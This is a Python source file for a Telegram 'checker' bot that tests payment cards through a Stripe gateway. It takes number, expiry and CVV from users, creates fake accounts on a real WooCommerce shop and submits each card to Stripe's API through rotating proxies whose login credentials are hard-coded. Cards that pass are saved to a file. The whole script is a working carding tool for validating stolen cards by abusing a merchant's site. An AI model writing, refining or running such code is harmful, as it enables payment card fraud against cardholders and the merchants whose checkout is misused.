#!/usr/bin/env python3
"""
Stripe Auth Gateway Telegram Checker Bot
Credits: @Eleosvanberg
Gateway: Stripe Auth
"""

import re
import json
import time
import random
import os
import requests
import uuid
import datetime
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes
import logging

# ==================== BOT CONFIGURATION ====================
BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"

AUTHORIZED_USERS = []
ADMIN_USERS = []

GATE = 'Stripe Auth'
CREDITS = "@Eleosvanberg"

# ==================== PROXY CONFIGURATION ====================
PROXIES_LIST = [
    {
        'http': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080',
        'https': 'http://1zSROyqOcIW6GkAz:zc3Xr2BpnYmE0Tb0@geo.g-w.info:10080'
    },
    {
        'http': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080',
        'https': 'http://oYWrVFpFkck6b5DA:AS2DJ7LsW7VCeGIH@geo.g-w.info:10080'
    },
]

USE_PROXIES = True

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

user_stats = {}


def gen_random_user_agent():
    """Generate a random User-Agent string"""
    platforms = ['Windows NT 10.0', 'Windows NT 11.0', 'Macintosh']
    chrome_versions = [f'{random.randint(120, 142)}.0.{random.randint(0, 9999)}.{random.randint(0, 999)}' for _ in range(3)]
    
    platform = random.choice(platforms)
    chrome_version = random.choice(chrome_versions)
    
    return f'Mozilla/5.0 ({platform}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version} Safari/537.36'


def get_random_proxy():
    """Get a random proxy from the proxy list"""
    if USE_PROXIES and PROXIES_LIST:
        proxy = random.choice(PROXIES_LIST)
        logger.info(f"Using proxy: {proxy['http'].split('@')[1]}")
        return proxy
    return None


def parse_card_info(lista):
    """Parse card information from input string"""
    matches = re.findall(r'(\d+)', lista)
    
    if len(matches) >= 4:
        cc = matches[0]
        mes = matches[1].zfill(2)
        ano = matches[2]
        cvv = matches[3]
        
        if len(ano) == 2:
            ano = '20' + ano
        
        return cc, mes, ano, cvv
    
    return None, None, None, None


def generate_stripe_ids():
    """Generate Stripe IDs"""
    def random_hex(length):
        return ''.join(random.choices('0123456789abcdef', k=length))
    
    guid = f"{random_hex(8)}-{random_hex(4)}-{random_hex(4)}-{random_hex(4)}-{random_hex(12)}"
    muid = f"{random_hex(8)}-{random_hex(4)}-{random_hex(4)}-{random_hex(4)}-{random_hex(12)}"
    sid = f"{random_hex(8)}-{random_hex(4)}-{random_hex(4)}-{random_hex(4)}-{random_hex(12)}"
    client_element = f"{random_hex(8)}-{random_hex(4)}-{random_hex(4)}-{random_hex(4)}-{random_hex(12)}"
    
    return guid, muid, sid, client_element


def generate_fake_email():
    """Generate fake email"""
    domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'hotmail.com']
    username = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=random.randint(8, 12)))
    return f"{username}@{random.choice(domains)}"


def check_card_stripe(lista):
    """Check card using Stripe gateway"""
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        return {
            "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
            "Response": "Invalid card format",
            "Took": "0.0",
            "Retries": 0,
            "Gateway": "Stripe"
        }
    
    retry_count = 0
    start_time = time.time()
    
    logger.info(f"[Stripe] Checking card: {cc[:6]}...{cc[-4:]}")
    
    session = requests.Session()
    base_url = 'https://dilaboards.com'
    user_ag = gen_random_user_agent()
    guid, muid, sid, client_element = generate_stripe_ids()
    proxy = get_random_proxy()
    
    # Step 1: Get initial page
    url_1 = f'{base_url}/en/moj-racun/add-payment-method/'
    headers_1 = {
        'User-Agent': user_ag,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1',
    }
    
    try:
        response_1 = session.get(url_1, headers=headers_1, proxies=proxy, timeout=30)
        regester_nouce = re.findall('name="woocommerce-register-nonce" value="(.*?)"', response_1.text)[0]
        pk = re.findall('"key":"(.*?)"', response_1.text)[0]
        time.sleep(random.uniform(0.3, 0.8))
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Request 1 Failed: {str(e)[:50]}", "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Stripe"}
    
    # Step 2: Register account
    url_2 = f'{base_url}/en/moj-racun/add-payment-method/'
    headers_2 = {
        'User-Agent': user_ag,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': base_url,
        'Referer': url_1,
    }
    
    data_2 = {
        'email': generate_fake_email(),
        'wc_order_attribution_source_type': 'typein',
        'wc_order_attribution_referrer': '(none)',
        'woocommerce-register-nonce': regester_nouce,
        '_wp_http_referer': '/en/moj-racun/add-payment-method/',
        'register': 'Register',
    }
    
    try:
        response_2 = session.post(url_2, headers=headers_2, data=data_2, proxies=proxy, timeout=30)
        ajax_nonce = re.findall('"createAndConfirmSetupIntentNonce":"(.*?)"', response_2.text)[0]
        time.sleep(random.uniform(0.3, 0.8))
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Request 2 Failed: {str(e)[:50]}", "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Stripe"}
    
    # Step 3: Create payment method with Stripe
    url_3 = 'https://api.stripe.com/v1/payment_methods'
    headers_3 = {
        'User-Agent': user_ag,
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://js.stripe.com',
        'Referer': 'https://js.stripe.com/',
    }
    
    data_3 = {
        'type': 'card',
        'card[number]': cc,
        'card[cvc]': cvv,
        'card[exp_year]': ano,
        'card[exp_month]': mes,
        'billing_details[address][postal_code]': '11081',
        'billing_details[address][country]': 'US',
        'guid': guid,
        'muid': muid,
        'sid': sid,
        'key': pk,
    }
    
    try:
        response_3 = session.post(url_3, headers=headers_3, data=data_3, proxies=proxy, timeout=30)
        result_3 = response_3.json()
        
        if 'id' in result_3:
            pm = result_3['id']
            logger.info(f"Got Stripe PM: {pm[:20]}...")
        else:
            error_msg = result_3.get('error', {}).get('message', 'Unknown error')
            return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": error_msg, "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Stripe"}
        
        time.sleep(random.uniform(0.3, 0.8))
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Stripe API Failed: {str(e)[:50]}", "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Stripe"}
    
    # Step 4: Confirm setup intent
    url_4 = f'{base_url}/en/'
    headers_4 = {
        'User-Agent': user_ag,
        'Accept': '*/*',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'X-Requested-With': 'XMLHttpRequest',
        'Origin': base_url,
        'Referer': url_1,
    }
    
    params_4 = {
        'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent',
    }
    
    data_4 = {
        'action': 'create_and_confirm_setup_intent',
        'wc-stripe-payment-method': pm,
        'wc-stripe-payment-type': 'card',
        '_ajax_nonce': ajax_nonce,
    }
    
    try:
        response_4 = session.post(url_4, headers=headers_4, params=params_4, data=data_4, proxies=proxy, timeout=30)
        response_json = response_4.json()
        total_time = time.time() - start_time
        
        if response_json.get("success"):
            with open('Stripe_Approved.txt', 'a') as f:
                f.write(lista + '\n')
            
            return {
                "Status": "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱 ✅",
                "Response": "Payment method added successfully",
                "Took": f"{total_time:.1f}",
                "Retries": retry_count,
                "Gateway": "Stripe"
            }
        else:
            error_msg = response_json.get("data", {}).get("error", {}).get("message", "Your card was declined.")
            return {
                "Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌",
                "Response": error_msg[:100],
                "Took": f"{total_time:.1f}",
                "Retries": retry_count,
                "Gateway": "Stripe"
            }
    except Exception as e:
        return {"Status": "𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱 ❌", "Response": f"Request 4 Failed: {str(e)[:50]}", "Took": f"{time.time() - start_time:.1f}", "Retries": retry_count, "Gateway": "Stripe"}


# ==================== TELEGRAM BOT HANDLERS ====================

def is_authorized(user_id):
    """Check if user is authorized"""
    if not AUTHORIZED_USERS:
        return True
    return user_id in AUTHORIZED_USERS or user_id in ADMIN_USERS


def update_stats(user_id, status):
    """Update user statistics"""
    if user_id not in user_stats:
        user_stats[user_id] = {"total": 0, "approved": 0, "declined": 0}
    
    user_stats[user_id]["total"] += 1
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in status:
        user_stats[user_id]["approved"] += 1
    else:
        user_stats[user_id]["declined"] += 1


async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /start command"""
    user = update.effective_user
    user_id = user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ <b>Unauthorized Access</b>\n\nContact admin for access.", parse_mode='HTML')
        return
    
    welcome_message = (
        f"👋 <b>Welcome {user.first_name}!</b>\n\n"
        f"🔐 <b>Gateway:</b> {GATE}\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}\n\n"
        f"📝 <b>How to use:</b>\n"
        f"• Send card in format: <code>CC|MM|YY|CVV</code>\n"
        f"• Or use: <code>/check CC|MM|YY|CVV</code>\n\n"
        f"📊 <b>Commands:</b>\n"
        f"• /check - Check a card\n"
        f"• /stats - View your statistics\n"
        f"• /help - Show help message\n\n"
        f"⚡ <b>Status:</b> Online & Ready!"
    )
    
    await update.message.reply_text(welcome_message, parse_mode='HTML')


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /help command"""
    help_text = (
        "📚 <b>Bot Help Guide</b>\n\n"
        "🔹 <b>Card Format:</b>\n"
        "<code>4532015112830366|12|2025|123</code>\n\n"
        "🔹 <b>Supported Formats:</b>\n"
        "• CC|MM|YYYY|CVV\n"
        "• CC|MM|YY|CVV\n"
        "• CC MM YYYY CVV\n"
        "• CC/MM/YYYY/CVV\n\n"
        "🔹 <b>Commands:</b>\n"
        "• /start - Start the bot\n"
        "• /check [card] - Check a card\n"
        "• /stats - View statistics\n"
        "• /help - This message\n\n"
        f"💳 <b>Gateway:</b> {GATE}\n"
        f"👨‍💻 <b>Credits:</b> {CREDITS}"
    )
    
    await update.message.reply_text(help_text, parse_mode='HTML')


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stats command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    stats = user_stats.get(user_id, {"total": 0, "approved": 0, "declined": 0})
    
    stats_message = (
        "📊 <b>Your Statistics</b>\n\n"
        f"✅ <b>Approved:</b> {stats['approved']}\n"
        f"❌ <b>Declined:</b> {stats['declined']}\n"
        f"📈 <b>Total Checked:</b> {stats['total']}\n\n"
        f"🎯 <b>Success Rate:</b> {(stats['approved']/stats['total']*100 if stats['total'] > 0 else 0):.1f}%"
    )
    
    await update.message.reply_text(stats_message, parse_mode='HTML')


async def check_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /check command"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    if context.args:
        lista = ' '.join(context.args)
    else:
        await update.message.reply_text(
            "❌ <b>Invalid Format</b>\n\n"
            "Usage: <code>/check CC|MM|YY|CVV</code>\n"
            "Example: <code>/check 4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    await process_card_check(update, lista, user_id)


async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle regular text messages (card input)"""
    user_id = update.effective_user.id
    
    if not is_authorized(user_id):
        await update.message.reply_text("❌ Unauthorized access!")
        return
    
    lista = update.message.text.strip()
    
    if re.search(r'\d{13,19}', lista):
        await process_card_check(update, lista, user_id)
    else:
        await update.message.reply_text(
            "❓ <b>Invalid Input</b>\n\n"
            "Please send a valid card in format:\n"
            "<code>CC|MM|YY|CVV</code>\n\n"
            "Or use /help for more information.",
            parse_mode='HTML'
        )


async def process_card_check(update: Update, lista: str, user_id: int):
    """Process card checking"""
    cc, mes, ano, cvv = parse_card_info(lista)
    
    if not all([cc, mes, ano, cvv]):
        await update.message.reply_text(
            "❌ <b>Invalid Card Format</b>\n\n"
            "Please use format: <code>CC|MM|YY|CVV</code>\n"
            "Example: <code>4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    checking_msg = await update.message.reply_text(
        f"🔄 <b>Checking Card...</b>\n\n"
        f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
        f"🟣 <b>Gateway:</b> {GATE}\n\n"
        f"⏳ Please wait...",
        parse_mode='HTML'
    )
    
    result = check_card_stripe(lista)
    
    update_stats(user_id, result["Status"])
    
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result["Status"]:
        response_message = (
            f"✅ <b>APPROVED</b> ✅\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🟣 <b>Gateway:</b> {result['Gateway']}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}\n\n"
            f"💾 <b>Saved to:</b> Stripe_Approved.txt"
        )
    else:
        response_message = (
            f"❌ <b>DECLINED</b> ❌\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🟣 <b>Gateway:</b> {result['Gateway']}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}"
        )
    
    await checking_msg.edit_text(response_message, parse_mode='HTML')


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")
    
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "❌ <b>An error occurred!</b>\n\nPlease try again later.",
            parse_mode='HTML'
        )


def main():
    """Main entry point"""
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("ERROR: Please set your BOT_TOKEN in the script!")
        print("Get your token from @BotFather on Telegram")
        return
    
    print("Starting Stripe Auth Checker Bot...")
    print(f"Gateway: {GATE}")
    print(f"Credits: {CREDITS}")
    print("Initializing...\n")
    
    application = Application.builder().token(BOT_TOKEN).build()
    
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("check", check_command))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    application.add_error_handler(error_handler)
    
    print("Bot started successfully!")
    print("Bot is now running... Press Ctrl+C to stop.\n")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
